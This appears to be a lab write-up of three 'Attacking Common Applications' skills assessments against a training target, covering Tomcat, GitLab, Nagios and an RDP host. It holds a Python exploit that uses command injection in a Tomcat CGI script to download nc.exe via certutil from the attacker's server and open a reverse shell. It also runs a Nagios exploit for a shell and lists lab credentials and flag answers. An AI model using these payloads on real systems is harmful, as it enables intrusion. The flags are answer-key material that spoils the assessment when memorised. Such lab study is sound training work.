---
icon: shield-halved
noIndex: true
---


# Assessment of competencies

## Attacking Common Applications - Skills Assessment I

During a penetration test against the company Inlanefreight, you have performed extensive enumeration and found the network to be quite locked down and well-hardened. You come across one host of particular interest that may be your ticket to an initial foothold. Enumerate the target host for potentially vulnerable applications, obtain a foothold, and submit the contents of the flag.txt file to complete this portion of the skills assessment.

<details>

<summary>What vulnerable application is running?</summary>

{% code overflow="wrap" %}
```
nmap -sV -sC 10.129.9.180
```
{% endcode %}

* tomcat

</details>

<details>

<summary>What port is this application running on?</summary>

* 8080

</details>

<details>

<summary>What version of the application is in use?</summary>

* 9.0.0.M1

</details>

<details>

<summary>Exploit the application to obtain a shell and submit the contents of the flag.txt file on the Administrator desktop.</summary>

{% code overflow="wrap" %}
```bash
ffuf -w /usr/share/SecLists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -u "http://10.129.9.180:8080/cgi/FUZZ.bat"
```
{% endcode %}

* cmd.bat

{% code overflow="wrap" %}
```python
#!/usr/bin/env python3
import time
import requests
host='10.129.9.180'#add host to connect
port='8080'#add port of host {default:8080}
server_ip='10.10.14.67'#server that has nc.exe file to get reverse shell
server_port='80'
nc_ip='10.10.14.67'
nc_port='4444'
url1 = host + ":" + str(port) + "/cgi/cmd.bat?" + "&&C%3a%5cWindows%5cSystem32%5ccertutil+-urlcache+-split+-f+http%3A%2F%2F" + server_ip + ":" + server_port + "%2Fnc%2Eexe+nc.exe"
url2 = host + ":" + str(port) + "/cgi/cmd.bat?&nc.exe+" + server_ip + "+" + nc_port + "+-e+cmd.exe"
try:
    requests.get("http://" + url1)
    time.sleep(2)
    requests.get("http://" + url2)
    print(url2)
except:
    print("Some error occured in the script")
```
{% endcode %}

{% code overflow="wrap" %}
```bash
python3 -m http.server 80
```
{% endcode %}

{% code overflow="wrap" %}
```ballerina
nc -nvlp 4444
```
{% endcode %}

<figure><img src="../../../../../.gitbook/assets/image (3171).png" alt=""><figcaption></figcaption></figure>

* f55763d31a8f63ec935abd07aee5d3d0

</details>

## Attacking Common Applications - Skills Assessment II

During an external penetration test for the company Inlanefreight, you come across a host that, at first glance, does not seem extremely interesting. At this point in the assessment, you have exhausted all options and hit several dead ends. Looking back through your enumeration notes, something catches your eye about this particular host. You also see a note that you don't recall about the `gitlab.inlanefreight.local` vhost.

Performing deeper and iterative enumeration reveals several serious flaws. Enumerate the target carefully and answer all the questions below to complete the second part of the skills assessment.

<details>

<summary>What is the URL of the WordPress instance?</summary>

{% code overflow="wrap" %}
```
http://blog.inlanefreight.local
```
{% endcode %}

</details>

<details>

<summary>What is the name of the public GitLab project?</summary>

* Virtualhost

</details>

<details>

<summary>What is the FQDN of the third vhost?</summary>

{% code overflow="wrap" %}
```
monitoring.inlanefreight.local
```
{% endcode %}

</details>

<details>

<summary>What application is running on this third vhost? (One word)</summary>

{% code overflow="wrap" %}
```
nagios
```
{% endcode %}

</details>

<details>

<summary>What is the admin password to access this application?</summary>

* [http://gitlab.inlanefreight.local:8180/root/nagios-postgresql/-/blob/master/INSTALL](http://gitlab.inlanefreight.local:8180/root/nagios-postgresql/-/blob/master/INSTALL)

oilaKglm7M09@CPL&^lC

</details>

<details>

<summary>Obtain reverse shell access on the target and submit the contents of the flag.txt file.</summary>

{% code overflow="wrap" %}
```bash
python3 49422.py http://monitoring.inlanefreight.local/ nagiosadmin 'oilaKglm7M09@CPL&^lC' 10.10.14.67 4444
```
{% endcode %}

{% code overflow="wrap" %}
```bash
nc -nvlp 4444
```
{% endcode %}

{% code overflow="wrap" %}
```bash
find / -name "*flag*.txt" 2>/dev/null
```
{% endcode %}

* afe377683dce373ec2bf7eaf1e0107eb

</details>

## Attacking Common Applications - Skills Assessment III

During our penetration test our team found a Windows host running on the network and the corresponding credentials for the Administrator. It is required that we connect to the host and find the `hardcoded password` for the MSSQL service.

<details>

<summary>What is the hardcoded password for the database connection in the MultimasterAPI.dll file?</summary>

{% code overflow="wrap" %}
```bash
xfreerdp3 /v:10.129.95.200 /u:Administrator /p:'xcyj8izxNVzhf4z' /floatbar +clipboard /cert:ignore /size:90%
```
{% endcode %}

* C:\inetpub\wwwroot\bin\multimasterapi.dll

> `s e r v e r = l o c a l h o s t ; d a t a b a s e = H u b _ D B ; u i d = f i n d e r ; p a s s w o r d = D 3 v e L 0 p M 3 n T ! ;`

</details>
